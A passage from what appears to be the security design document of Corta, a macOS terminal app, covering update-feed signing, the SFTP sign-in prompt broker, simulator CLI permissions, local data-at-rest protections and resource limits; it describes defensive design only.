Sparkle 2.11's `generate_appcast` writes one channel-level
`sparkle:bundleIdentifier` while signing. The check admits that element
only when its text is `dev.noahqin.Corta`, once. The app leaves
`SURequireFeedBundleIdentifier` unset. That key rejects a feed which lacks
the element, and the element appears when the release's feed is signed.
Clients ignore it until a later release requires it, after a feed that
already carries it is live.

The feed item is then held to `corta-release-check --appcast
--require-notarized` — build number, enclosure URL, exact length,
signature, Developer ID, staple, Gatekeeper — before a pull request
carries it to `main` through the ordinary checks. The key has no
revocation path (a new public key is unknown to every copy that has not
updated), which is why it lives in an environment no pull request or
other branch can reach rather than as a plain repository secret, and why
every third-party action and Sparkle's own tools in that workflow are
pinned by hash. The Developer ID certificate
`release.yml` signs with and the App Store Connect API key it notarises
with sit in the same environment; the
certificate reaches the runner only inside a keychain the job creates
and deletes.

Since 1.1.9, updates use a Developer ID signed, notarised disk image, with
the app also notarised and stapled (D26). The feed retains historical ZIP
entries; both formats keep EdDSA verification. Signed-feed enforcement,
zero grace period and verification before mounting/extraction are unchanged.

### 4.8 SFTP's sign-in questions are a fourth trust boundary

An SFTP connection's `ssh` asks for a password, a key passphrase, a
one-time code or a new host key through `SSH_ASKPASS` (D27): it runs
Corta's own executable with the question, and that process carries it to
the app over a Unix socket. Whatever reaches that socket could try to have
a question shown — or read an answer — so a request is answered only when
all of these hold:

- The socket sits in a fresh `0700` directory in the user's temporary
  folder (`mkdtemp`), mode `0600`, removed at quit.
- The request carries the token of a live connection — 32 random bytes,
  compared in constant time. The token is in that ssh's environment, and
  so in the environment of everything ssh itself runs: a `ProxyJump`'s
  inner ssh, a `ProxyCommand`, a `KnownHostsCommand`. Those are programs
  the user's own `~/.ssh/config` chose to run; `ChildEnvironment` keeps
  the token out of every shell Corta spawns.
- The sender (`LOCAL_PEERPID`) descends, within four generations, from an
  ssh that connection spawned — so a jump host's inner ssh may ask. The
  ssh is spawned suspended and recorded with its start time before it
  runs; a later process given the same pid after it exits has another
  start time and is refused. The token alone is not enough: the same
  user's processes can read ssh's environment.
- A closed connection's token is dead: the broker holds it weakly, and
  nothing listens again once the app has stopped the broker at quit.

The request is one line of at most 16 KiB, with five seconds to arrive whole
however it dribbles; at most sixteen clients may be sending one at a time, each
on a queue of its own, and one past that is dropped, which ssh reads as
cancelled. A dialog holds no thread. A prompt shown in a dialog is cleaned:
controls and concealing scalars as U+FFFD, at most 24 lines and 2,000
characters. Each dialog says the question comes from OpenSSH or the server: a
password or host-key prompt is usually the local ssh's own text and only a
keyboard-interactive prompt is the server's, and the app cannot tell which it
holds.

**Who is asking.** A dialog names the connection's destination only when the
asker's parent is the ssh that connection spawned. Anything further down — a
`ProxyJump`'s inner ssh, a `ProxyCommand` — gets a title saying an intermediate
step on the way to the destination is asking, and the line under its prompt
says the question is not from the destination. Without that, a compromised jump
host could collect the destination's password under a title naming the
destination, or have its own host key accepted as the destination's: the
host-key advice says this is not the destination's key. Distance is measured
from the kernel's view of the process tree, not from anything the server sends.
A server reached directly can still word a keyboard-interactive prompt however it
likes, and one at the far end of a jump is that destination's own question.

A host-key dialog defaults to Cancel, whoever asks. In the background Corta
bounces in the Dock rather than taking focus. The question hangs from the host's
SFTP browser, else a terminal window (the key one first) — never Settings, About
or another window that would seem to ask it — and with neither open it gets a
window of its own. The answer is written to that socket and nowhere else
— not stored, not logged — and the dialog closes, answering nothing, the moment
the asking process or the connection's ssh goes away, or the window it hangs on
closes. Whether a refusal ends the connection is decided once, by the broker,
from the whole prompt, and the dialog is told. A refused password or code — not
a key's passphrase, which only makes ssh skip that key — ends the connection's
ssh: `SIGTERM` to the admitted process, checked again by its start time, never
Corta itself — because OpenSSH reads a failed askpass as an empty answer and
would send it and ask again. Within §1's threat model a process already running
as the user is out of scope; the ancestry check exists so that one *reading*
ssh's environment cannot use the token on its own.

Two residuals are accepted, because ssh's wording is all there is to go on and a
server can copy it exactly. A keyboard-interactive prompt ending in ssh's
host-key question opens the host-key dialog: it has no field, and "Trust and
Connect" sends that server the word `yes`, not a key. One containing
"passphrase" gets a plain Cancel: ssh then asks again, up to its own limit, and
the connection's Cancel, closing its window, or the server running out of tries
ends that.

Elsewhere in the browser and in remote editing, what the far end chose — a
STATUS message, a file name, a path, a server's banner in ssh's error output —
reaches a confirmation or an error line through one function: the same scalars
replaced, and bounded (`SFTPBrowserModel.peerText`, 2,048 scalars). The name
sent back to the server stays as it came, which is why a Rename field starts
from the raw name.

**SFTP files stay remote until requested.** The table resolves file
icons by extension. Quick Look and Share explicitly request a regular
file through the transfer queue, check the connection generation and
use a private staging area. A preview releases its copy when closed.
Cancelling the share picker releases its staged copy. A service that
requests a delegate can read the file after the browser closes. Corta
tracks each shared URL and releases that copy when the service reports
success or failure. If no delegate is requested, browser teardown releases
the staged copy. If a service keeps its delegate and never identifies the
file in a result, its copy can remain staged until the service releases
the delegate or Corta quits. Other apps can retain their own copies.
Check the file and the destination before sharing. File coordination during remote editing only coordinates
local readers and writers. Remote conflict checks still apply.

### 4.9 Local status and themes cross no boundary

The optional status bar reads local public OS counters and metadata. It neither
runs shell commands for polling nor connects to remote hosts, and sends no
metrics or host details over the network. All windows share one sampler, which
stops when no enabled bar is visible. The privacy manifest declares required
API reasons; it does not grant additional permissions or claim telemetry.

Custom themes are settings stored through the existing configuration store.
The graphical editor validates draft names/colors and checks for concurrent
edits before saving. Input-source badges use OS metadata, not keystroke contents;
private IME modes are deliberately left unknown. Neither feature changes the
execution or clipboard trust boundaries described above.

### 4.10 Local simulator IPC (`simulator-cli`)

The Android controller connects to the local emulator over loopback.
Corta requests an ephemeral port with JWT authentication on startup.
The screenshot, sensor, input and notification streams do not require
opening a remote listener. Keep emulator credentials private.

The sidebar can display the Duo model with the CLI disabled. Device
frame loads the selected Xcode's DeviceKit into the app process. Corta
checks that the resolved executable stays within its framework and checks
the framework's Apple signature and bundle identifier before loading.
The private API and its plug-ins depend on the local Xcode installation.
The optional pose adapter is built from local Swift sources. It loads
from the app’s Frameworks directory only after validating DeviceKit and
matching its version and Xcode build. The build produces a type module and
linker stub in the intermediates directory. No Apple framework or device
asset is copied into the app. A different DeviceKit build retains the
standard controls. The CLI cannot load an alternative adapter.

The optional canvas adapter has its own load check. It requires the
tested DeviceKit build plus the Apple signatures, bundle identifiers
and version 699.4 of CoreDevice and CoreDeviceUtilities. It uses a
barrier on the selected simulator's existing input channel and reads
mechanical angle samples for the native view. Its absence leaves the
pose controls usable. No angle, orientation or touch is sent during
preparation. Selection of a display for capture stays on the public
command line path.

On the tested Xcode version, creating a DeviceKit view starts
bidirectional clipboard sync by default, even in a non-key window.
Before creating a device view or controls, Corta sets
`pasteboardSyncEnabled` to false for that simulator in the current
process's volatile argument domain. The change does not persist in
Device Hub. This is an Xcode implementation detail. Other simulator
clients can still sync the clipboard. Explicit paste and text input
remain separate actions. Recheck the effective setting on newer builds.

The optional iOS `pinch` action uses the same simulator HID service and
input permission as taps. It targets a single simulator, holds both
contacts on the original panel and lifts them on cancellation. A
successful input request does not prove that the app accepted a gesture.

Screenshot and video requests query the active integrated display
through `devicectl`. They supply its numeric ID to `simctl io`. Two
failed or ambiguous queries stop the request. Only repeated single-screen
preview snapshots reuse a short-lived display ID.
Use a trusted Xcode. Screen only avoids constructing the native view.
Android frame artwork comes from the local SDK or the built-in fallback.
Neither mode requires a web service for device skins.

Opening the sidebar or filtering installed apps leaves CLI access off by
default. **Enable & Continue** in the setup guide applies the selected
limits on the permissions a user can grant. The following step can write
instructions for selected tools. Skip it to leave those files alone.
After partial success, check which
files were updated before retrying. See [simulator settings](CONFIGURATION.md#simulator-testing).

Enabling the CLI adds `Contents/Resources/bin` to new regular shells and
exposes a Unix socket in a per-run `0700` directory.
The socket mode is `0600`. The server checks the effective UID, a random
32-byte token scoped to the pane and the live pane identity. Child processes
inherit this bearer credential and share its grants. Enable the CLI only
in trusted environments. Private panes receive no credential.

Basic access covers discovery and limited status and capability queries.
Screen details, recording paths and the foreground app require capture
permission. Installation also requires control. Settings limit which
purposes the user can grant through **Shell ▸ Terminal and Connection ▸ Simulator Permissions…**.
Each grant lasts 15 minutes on a monotonic clock and applies to one pane.

Revocation, expiry and narrower settings cancel pending work and stop the
pane's recordings. Revoking extra permissions leaves basic discovery
available. Shell exit, pane closure or disabling IPC revokes the credential.
A replacement shell gets a new identity. Operations already sent to a
device can take effect, and explicit exports remain on disk.

- Fixed actions cover iOS and Android discovery, boot, install, launch, status, inspection, assertions, input, fold and unfold on compatible devices, captures and closure. The API exposes no general shell or terminal input. When a device is selected, a CLI command needs `run` to target a different one. A person can switch devices in the sidebar. Optional `--expect-udid` and `--selection-epoch` checks detect stale selections. A failed response does not undo an action the guest already received. Shutdown is restricted to unshared Corta-owned devices.
- Input is limited to 64 KiB per request. The server admits 16 clients including running commands. Device mutations are serialized by rejecting concurrent operations. Subprocess pipes, image dimensions and wait durations are bounded.
- `text` can replace the guest clipboard, which may sync with the host. Arguments may appear in shell history. Inspections, captures and recordings can include sensitive information. Native inspection skips nodes marked as password or secure fields. The iOS helper runs in a separate process with a restricted environment. It receives input text on standard input. Only inspection can retry reading a transient empty tree. Insertion is never replayed by the helper. It uses the simulator accessibility bridge for the foreground guest app. OCR fallback and image captures have no semantic password detection. Inspection is opt-in.
- Android PNG captures travel over stdout. iOS uses a unique private file, removed after each capture. Private screenshots are pruned on capture by age, count and bytes and removed on disable or quit. Android live frames use a private temporary mapping. A local emulator public key is removed when its registration is released.
- PNG and MP4 exports use new, owner-only files in home or temporary directories. Android recording uses a unique device file. Successful exports are checked for a playable video track before device cleanup. Failed exports can leave recovery copies on the device or in a private staging directory. Explicit exports persist.
- A recording reserves its device before asynchronous setup. Revoking
  a pane during setup cancels the pending recording. The app requests a
  save after 170 seconds. On iOS the bundled helper accepts a device UUID,
  a staging UUID and an optional numeric display ID. It runs a fixed
  `simctl io` command and interrupts its own recorder if Corta exits or
  180 seconds elapse. A crash can leave an unpublished staging file.

### 4.11 Navigation and production hosts

Quick Jump reads Git metadata off the main thread only for confirmed
local working directories. It limits the files and entries examined,
rejects symbolic links at the metadata leaf and requires matching
pointers for linked checkouts. No Git hook or repository command runs.
A recent directory is a suggestion from terminal reports. Opening one
requires an explicit user choice.

Failure inspection, keyboard selection of command output and command-scoped
workspace search require retained prompt, output-start and completion
marks. The shell supplies these marks, so they cannot authenticate output.
**Copy Context** uses the local clipboard. **Reuse Recent Argument…**
scans the current pane on request and adds a quoted word to its draft
without keeping a separate history. Review both the text and destination
before pasting. Credential filters can miss sensitive values.

Server labels are local rules for Corta-initiated SSH targets. Terminal
reports cannot assign a trusted staging badge or remove a production
warning. With a production rule active, unverified remote destinations
require explicit paste consent too. The destination and terminal session
are checked again after review. Shell commands, jump hosts and same-user
processes can obscure the actual destination. These labels give context
and do not authenticate the remote host. The managed editor flags uploads
to production and defaults to dismissal. Running a command from history
and overwriting or deleting a file in the SFTP browser have no extra
production-specific prompt. Ordinary operation-specific confirmations
still apply. These checks do not intercept commands typed directly into
the shell or executed by scripts.

### 4.12 Terminal settings import

The iTerm2 and Ghostty importer accepts regular files up to 1 MiB. It maps
recognized settings to a limited set of Corta configuration lines and
shows them before appending. It ignores commands, environment values,
triggers, connection details and include directives. Conflicting shortcuts
are skipped. The last import retains one in-memory backup until Corta quits.
Undo checks the current file first to avoid overwriting subsequent edits.

## 5. Data at Rest

**Private windows.** Corta keeps the live scrollback and shell integration data in memory. A private pane is excluded from restoration, workspace capture, reopening closed splits, shared search, recent failures, agent transfers and the global waiting queue. It adds no recent directory or SSH host, posts no program notifications, receives no simulator CLI credential and refuses terminal-initiated clipboard writes. Private spawns set `HISTFILE=/dev/null` and `SHELL_SESSIONS_DISABLE=1`. The standard zsh startup wrapper restores this history setting and sets `SAVEHIST=0` after the user’s `.zshrc` and again after `.zlogin` for login shells. Managed remote edits are disabled because they require persistent local copies. An isolated Files browser still permits explicit uploads and downloads. Saving or deleting a Remote Project changes the shared project list even from a private window. Private mode cannot control shell history, SSH files, child processes, remote servers or local clipboard readers. Deliberate exports and downloads persist.

**Clipboard and redaction.** Automatic selection copies use the macOS current-host-only option by default. An explicit `copy-on-select-local-only = false` restores Universal Clipboard eligibility in regular windows. Private windows suppress automatic copies and use local-only terminal copies. Local apps and clipboard managers may still read the clipboard. Agent draft masking is a local, reversible preview of the bounded source snapshot. Rules can miss custom, split or truncated secrets. The text you confirm is the text handed to the destination composer. The terminal buffer, ordinary copies and file exports retain their original text.

**Terminal contents are not automatically persisted.** Scrollback routinely
contains credentials. Cold scrollback compression and search indexes remain
in memory; neither creates a history file. Copy/export commands are explicit exceptions: a user
can save selected text, command output, or the whole terminal through a
Save panel. The file is written owner-only (`0600`); the destination and any
later sharing are the user's choice.

**A save that dies leaves a copy.** State files are replaced atomically
through a temporary beside them, `.<name>.<uuid>`, owner-only. A crash or power
loss between its write and its rename leaves that temporary, holding what the
file held, where Clear History does not reach it. At launch, off the main
thread, those older than five minutes are removed from Application Support and
the RemoteEdit folder; only that exact name shape, only regular files.

**State directories and files are owner-only** as hardening: `~/Library` already
keeps other accounts out. Directories Corta creates for state are `0700`, and a
state file an older build left wider is tightened, its ACL cleared, as it loads.

**Moved-folder hints are private to this Mac.** Alongside the library,
an owner-only `workspace-folders.plist` can hold up to 256 local paths
and Foundation bookmarks. Treat these as sensitive path metadata. The
hints are omitted from workspace exports. Resolving a hint suppresses UI
and mounting. It never authorizes a path change. Review and confirm the
mapping before saving. Old hints may persist until the background update
finishes.

**Saved workspaces contain local plaintext metadata.** Corta writes
`workspaces.json` in Application Support with mode `0600` on explicit
save, save as, rename, relocation, removal or clear, and auto-saves open
workspaces (debounced, plus on window close and quit) independently of
the restore switches. Workspace names, user-assigned tab names and
confirmed local directories can reveal project information.
The layout also records tab and pane IDs, preferred window size, split
proportions, selected tab, initial focus, and manual connection or preset choices with optional
local fallback folders. Auto-save only persists kernel-confirmed local
directories, never creates missing directories or writes when nothing
changed, preserves pending recovery cards and one-time local overrides
(including Use Home Once on an offline local folder and hand-typed `ssh`
in a local shell), keeps remote and preset slots manual, strips local
fallbacks from imported pending manual panes, pauses during workspace
sheets/alerts, detaches any open window when relocating paths, merges
strictly into the latest record on disk under lock (preserving concurrent
renames and never resurrecting deleted entries), and omits window
coordinates, terminal output, commands, drafts, credentials, environment
variables, host targets and preset definitions. Inspect or remove layouts
under **Settings ▸ Workspaces**. Clearing saved workspaces under **Privacy &
Security ▸ Local Data** also schedules removal of their local folder bookmarks.
Running windows, restoration files and remote project links are independent.
Private windows cannot be saved as workspaces.

Opening a saved layout requires the designated local start directory to
be usable when spawning its shell. An unavailable directory leaves that
pane waiting. Connection and preset panes require a user action on each
manual open. Corta does not derive a host or command from a workspace
name, window title or terminal output. Agent labels add navigation
context without expanding which panes an agent can read.

**Reusing a layout requires explicit source and target folders.** Corta
checks path components and resolved directories on both sides, then
checks the chosen destinations again at confirmation. A temporary open
creates an ordinary window without writing to the workspace library.
Saving a copy or relocating stores reviewed, resolved start paths.
Local shell creation checks the path against an open directory descriptor
and starts in that directory. A slot left for manual recovery has no
executable path. A remote or preset slot remains manual, even if its
optional local alternative was mapped.

A library containing these guarded paths or explicit folder choices uses
version 2. Older readers reject that version and preserve the file.
Ordinary records alone still use version 1. A pending guarded path or
folder choice in automatic restoration requires a version 4 tab. Version 3
readers skip those tabs and preserve the newer state file.

**Custom session restoration saves plaintext metadata.**
`restore-windows` defaults to `true`. `restore-ssh-destinations` defaults to
`false`. `state.json` can contain window geometry, split layout, focused pane,
working directories, preset identifiers and launch metadata. Version 3
also includes workspace, tab and pane identifiers and pending pane choices, which can
include local paths. A pending choice survives removal of its workspace
and waits for explicit action after restoration. The destination
of a pane the connect sheet opened over SSH (host, user, port, and the identity
file's path; never the key's contents) is written only when
`restore-ssh-destinations` is on. Pending workspace slots never store
preset names or SSH destinations. Version 4 can also retain a pending mapped or pathless local start.

Turning off `restore-windows` stops restoration. The next layout save or
quit clears the live `state.json` and `restore-in-progress` marker.
The following recovery copies can still contain private layout metadata.

- `state.failed-restore.json` holds a layout set aside after a failed restore.
- `state.unread.json` preserves original data Corta could only partly read.
- `state.pre-v2.json` preserves a readable legacy layout before V2 replaces it.
  If an existing copy differs, Corta leaves the legacy layout and copy intact.

Clearing saved workspaces or disabling restoration leaves these copies in
place. No automatic expiry is applied. New state files use owner-only
permissions (`0600`), as do `directory-history.json` and `recent-hosts.json`.
Saved directories and host/preset metadata may themselves be sensitive.

This is separate from AppKit restoration. Terminal windows set
`isRestorable = false` to prevent macOS restoring stale frames or retaining
terminal content; `applicationSupportsSecureRestorableState` is not the
policy switch for Corta's own JSON metadata.

**Long-task notifications carry no terminal content.** Beneath Corta's pane
name they report the outcome, duration and, when available, the foreground
process name sampled from macOS while the job runs. Only names of 1–32
ASCII letters, digits or `+ - . _` qualify. Notification Center can retain
that name and show it on the lock screen. Corta never uses the command
line, arguments, grid text or OSC 0/2 title to name a task.

**Program notifications are an explicit exception, and off by default:** when
`notify-from-programs = true`, bounded OSC 9/777/99 title/body text
can reach Notification Center, including the lock screen and its separate
retention store. It is labelled as a pane message, stripped of controls and
concealing scalars, capped at 2,048 UTF-8 bytes, coalesced into one mutable
notice per pane and delivered at most once every five seconds per pane.
This can include secrets a program deliberately puts in its notification.
Disable the setting to keep such text out. OSC 7501 blocked notices contain
only Corta's fixed text for the reported reason. Pane teardown removes its
program notice and cancels pending delivery and expiry.

**The config file holds settings only** (M6.1). It is a plain text file
at `~/.config/corta/config` with no credential-shaped field, and nothing
from the terminal stream is ever written into it.

**Remote project links are separate local plaintext records.** The
private project panel opens independent private SSH and SFTP sessions.
Explicit changes to the project list are shared across windows. Saving a
link writes the workspace UUID, host or SSH alias, optional username and
port, alias selection flag and absolute remote directory to
`remote-projects.json` in Application Support (mode `0600`). The user
enters these or picks an alias. No pane report, window title or pending
card supplies a destination. The file contains no key paths, passwords
or prompt answers. Removing a workspace leaves this independent record
available for removal under **Settings ▸ Workspaces ▸ Remote Projects…** or
**Window ▸ Remote Projects…**. A new
workspace with the same name cannot claim it.

An offline project review compares local copies with stored information.
It does not contact the server. Its 256 MiB read budget is shared across
the matching copies. Any copy that exceeds the remaining budget can be
unverified even if it is smaller than 256 MiB.

Selecting or typing an alias reads the host list from SSH configuration.
Corta checks that alias again when saving or connecting. This checks
the name, and OpenSSH resolves the actual destination and checks host
keys at connection time. Each launch asks for confirmation. SFTP passes
the directory as a listing path. The SSH terminal receives the normal
connection arguments only. Corta sends no directory change to a prompt.
The existing SSH and SFTP consent and credential handling still apply.

A project review matches Corta’s full connection key, including any
explicit user and port, and exact remote path components. It reads
local copies and the last known manifest without requesting a connection
or starting the retention pass. It cannot tell whether the remote file
changed since that observation. Reviewing copies cannot approve, replace
or discard a file. The existing remote-edit decision and conflict checks
still apply.

**Remote editing deliberately creates local files.** Managed copies and
approval snapshots live under Application Support/RemoteEdit. Directories
are restricted to mode 0700 and files to 0600; reused copies are tightened
when opened. Local cleanup requires a fresh SHA-256 matching both the
last remote transfer and the approved digest. Dismissing a change does
not make it disposable. Corta excludes active editors, open descriptors
reported by macOS, checks, transfers, conflicts and unresolved decisions.
An external editor that closes its descriptor and keeps a buffer across
Corta launches may be invisible. Review those buffers before cleanup.
Settings can request local removal without connecting to the server.
Automatic cleanup also requires 30 days without an open or change and
checks at most 32 copies and hashes at most 256 MiB per store load
(plus an EOF probe per file). Larger files stay. Approval
snapshots belong to a process-specific directory. Opening a remote copy
awaits maintenance asynchronously. A ⌘-click or Edit copies at most 64 MiB.
Downloads create partials with 0600 and refuse a partial-file
symlink. Download files and managed directories/files have inherited ACLs
cleared before use. This does not exclude administrators or backups; parent
storage policy and intentionally shared export destinations still matter.

**Incoming file promises create private local copies, and those copies are
temporary.** Each reception uses a fresh directory under Application
Support/DroppedFiles (the development stage when staged), excluded from backups.
The root and directories are 0700 with extended ACLs cleared; received regular
files are tightened to 0600 and have their ACLs cleared before use. Symlinks, hard
links, special files and callback paths outside that directory are refused: a hard
link shares its mode and ACLs with an original elsewhere. Original file-URL sources
are used where they are and are never chmod'd or deleted.

Every directory records its owner, a process ID and a per-launch identifier. A pane
owns the copies handed to it: they follow it to another tab or window and go when it
closes, in the background. A pane closed mid-reception fills nothing and removes
what arrives late. A quit removes this run's copies synchronously, for at most 1.5
seconds. A launch removes whatever earlier runs left, including a crash's, a
force-quit's and an older version's, and skips directories whose owner is still
alive. A reused process ID conservatively keeps a copy until a later launch.
Empty, cancelled or target-mismatched receptions are removed at once. **Clean Now**
in Settings removes everything but what is being received or uploaded and a live
sibling's copies, after saying that paths in use stop working.

Removal never follows a link: a directory is renamed aside and deleted with links
removed as links, the owner record is opened without following one, and a root that
is itself a symlink is refused. This trades a program's convenience for bounded
disk use: a path pasted into a long-running program stops working when its pane
closes or Corta quits, and an open file's space returns only when the last reader
closes it. Local snapshots can hold the space longer. Nothing is overwritten
before it is unlinked, so this is cleanup, not secure erasure.

The SFTP browser owns its incoming promise copies separately. Each successful
upload, including a successful retry, deletes its own source. Failed copies stay
available for Retry until the browser closes, which cancels receptions and
removes its remaining copies. No original user file is removed.

An upload writes a partial and renames it over the destination, so the
partial's mode is the file's from then on. A replaced regular file keeps its
own mode, set-id bits included, and its group where the server lets the owner
set it; a symbolic link that the upload replaces passes on its target's mode.
A new name asks for the source's permission bits at creation and the server's
umask narrows them, so a 0777 file from a FAT volume does not land
world-writable. While it fills, the partial grants group and others no more
than the result and the owner read and write; a replaced file's exact mode is
set by handle after the last write, never by a path that could be swapped.

Upload prompts bind to a SHA-256 digest of the edit. Upload sends a private
snapshot matching that digest, so an edit after the prompt needs another
approval and an edit during transfer cannot replace the approved bytes.
Remote preflight compares size/mtime and downloaded content with the stored
SHA-256 baseline. Older entries without a digest require a conflict decision.
This detects same-size/same-mtime changes, but SFTP does not supply an atomic
compare-and-swap: a remote writer can still race the preflight and rename.

Directory downloads reject existing destination symlink components. This
is protection against pre-existing local state, not a filesystem sandbox
against a local process deliberately swapping directories during a transfer.

**Development storage routing is not credential isolation.** `.dev` and
`CORTA_STAGE_DIR` redirect Corta-owned settings/state/cache. They inherit
HOME and SSH_AUTH_SOCK. Tests needing isolated authentication use temporary
keys, an explicit SSH configuration, `IdentityAgent none`, no forwarding,
and a separate known_hosts; never alter the user's SSH files.

After connection establishment, a remote-edit SFTP operation can go 120 seconds
without progress. An advancing transfer or a sign-in question resets the wait.
Expiry closes that connection, unwinds pending requests and offers the upload
decision again. Other operations sharing the connection also fail and must
reconnect. At most four idle clients are kept, for up to ten minutes each.

Remote editing requires an explicit `open-file-command`. Managed downloads,
including reused copies, never use LaunchServices' default file handler:
`.command`, `.terminal` and similar handlers can execute remote bytes locally.
The configured command remains the user's trusted editor choice and receives
separate arguments, never shell interpolation.

### User-requested Clear Screen

Clear Screen never requests a shell redraw through PTY input. At a ready
integrated prompt it moves retained grid lines and editor cursor metadata;
it does not feed prompt text back through the parser or write any control
character to the child. Unsubmitted commands stay unexecuted. Running main-
screen output keeps the existing erase behavior, while alternate-screen
applications are left intact. OSC prompt markers describe display boundaries;
they do not authorize execution.

## 6. Rules Summary

For quick reference during implementation and review:

1. Every byte from the PTY is hostile.
2. Never write attacker-supplied text back to the child's stdin.
3. Title query, OSC 52 read: not implemented, by design, not by omission.
4. Bracketed paste on by default; strip control characters from pastes.
5. URL schemes are allowlisted; nothing opens without a user action.
6. Every parser input has an explicit cap; unknown sequences are ignored
   cleanly.
7. Request no TCC permission Corta does not itself need.
8. Never automatically persist terminal text; document explicit export exceptions.

---

## 7. Resource accounting and validation boundaries

For every resource influenced by PTY or peer data, reviews must identify:
input and decoded limits, retained bytes/entries, ownership lifetime,
per-session and process-wide budgets, cancellation/teardown, and behaviour
when a limit is exhausted. A per-frame limit does not bound accumulated
state. Charge retained resources until release; return reservations on
failure, cancellation, replacement and owner teardown. Test both rejection
and recovery, including work finishing after cancellation.

OSC 133 prompts need no token and cost 18 bytes a pair, and each opens a
command record, so a flood is priced in records. Evicting one past
`command-history-limit` moves an index, amortized constant time at any limit: it
used to move the array, for 5.22 s of CPU per 4 MiB at the 10000 limit and
0.23 s at the default 512, against 0.03 s of plain text. That was CPU
amplification, not a frozen window; a snapshot waited 3.9 ms at most.

Program status has a per-session cap of one main slot plus 32 subtask slots,
matching Claude Code 2.1.310's maximum emitted set; past it the least recently
updated subtask makes way, so a stale one cannot hide a new wait; OSC 21337 has
one separate metadata slot and cannot evict typed state. Each status retains at
most 80 bytes of app name, 192 of title, 2,048 of message, 32 per colour field
and an id of 128 bytes, in at most eight segments of 32. Kitty
retains at most eight incomplete messages of 4,096 encoded bytes each; a
ninth replaces the oldest, so abandoned messages cannot shut out later ones,
and an oversized transmission is discarded through its final chunk. Close
requests queue apart from the pending notice, at most eight ids, so closing
one id never discards another's unread notice. One pending notice and one
blocked edge are coalesced per terminal. Sessions own all core
metadata; RIS and session teardown release it. Only the waiting-episode
counter continues across RIS, so a new wait is never mistaken for one
already announced. The app retains one pending
notice, one delivery callback and one expiry callback per pane, all cancelled
on pane teardown/session replacement. State-derived attention carries a
waiting-episode identity and is invalidated when that episode ends; independent
program messages survive. Delivery rechecks visibility after coalescing and
authorization, and a stale submission completes/removes before a replacement
may submit. Shell command boundaries release stale children, progress and
metadata after a CLI crash. Aggregate memory scales with the number
of live panes; there is no global notification-text history or unbounded queue.
The waiting-pane navigation queue retains at most one UUID per live blocked
pane, releases it on leaving blocked, session reset/exit or pane teardown,
and is never persisted.

The implementation has parser, title-stack, underline-colour, cluster, image, texture, SFTP frame,
request/writer, directory-list and tree limits. New paths must name their
budget explicitly rather than assuming another layer accounts for them.
Cancelled SFTP requests that still owe a wire reply have a separate 1,024-ID
budget; exhausting it closes the session with a protocol error and releases
the ledger. Those IDs are never recycled into live requests before a reply.
Senders waiting behind a full 32-request window are capped at 1,024; one past
that fails at once and the session goes on. A browser connection that does not
answer has 30 seconds per step, not counting a sign-in question on screen, and a
local file check before a transfer has five seconds on a thread of its own, with
at most eight left blocked per window; a mount that never answers costs those
threads and fails those rows, never the main thread.
Connected-browser directory listings and capacity queries use the same
30-second wait and retire the unresponsive connection on expiry.
Remote path breadcrumbs retain at most eight items (root, a folded ancestor,
and six trailing components), constructing only those prefixes. Slash trimming
walks the path once. Progress fractions sum peer sizes as floating point rather
than overflowing a fixed-width integer. Forward/backward tab processing stops
at the corresponding margin, regardless of the output's requested count.

An existing `.corta-part` name is a conflict under the default file-transfer
policy. Directory downloads reject staging-name collisions in the remote plan
and existing local partials before writing entries, even under a blanket
overwrite/resume choice; each file checks again before starting. Newly created
download partials use exclusive creation, so a file appearing after preflight
is neither truncated nor removed. Resuming or replacing an existing partial
requires an explicit single-file decision, except for automatic retries of a
partial whose device/inode identity belongs to the current download call.
These checks do not establish a
sandbox against a compromised local account racing already authorized files.
Glyph clusters are rejected before shaping beyond the core's 32-scalar
limit; oversized/non-finite ink is rejected before atlas eviction.
Directory proxy probes run away from the main actor, with at most two
filesystem checks process-wide and no pending queue. Under a hung mount the
proxy icon can remain absent; cancellation cannot interrupt a kernel stat.

The dated [follow-up verification record](https://github.com/noah-qin/Corta/blob/f632d5918653cc2feee28fe1baa0c0fd01e93c0e/docs/test-results/2026-10-02-follow-up.md)
separates repairs from available runtime evidence and environment limits.
It is not a claim that every supported machine or dependency path was tested.

---

## 8. History

Every security-relevant change up to 2026-10-14 was written up here as the
`S` series, S05–S21; that record is preserved at
[commit `ed9ea86`](https://github.com/noah-qin/Corta/blob/ed9ea86f793e20b211f6a79f886de389fadd7a3a/docs/SECURITY.md#7-change-log).
Since then a change's security reasoning lives in its pull request and
`CHANGELOG.md`, and this document records only the rule it leaves behind.
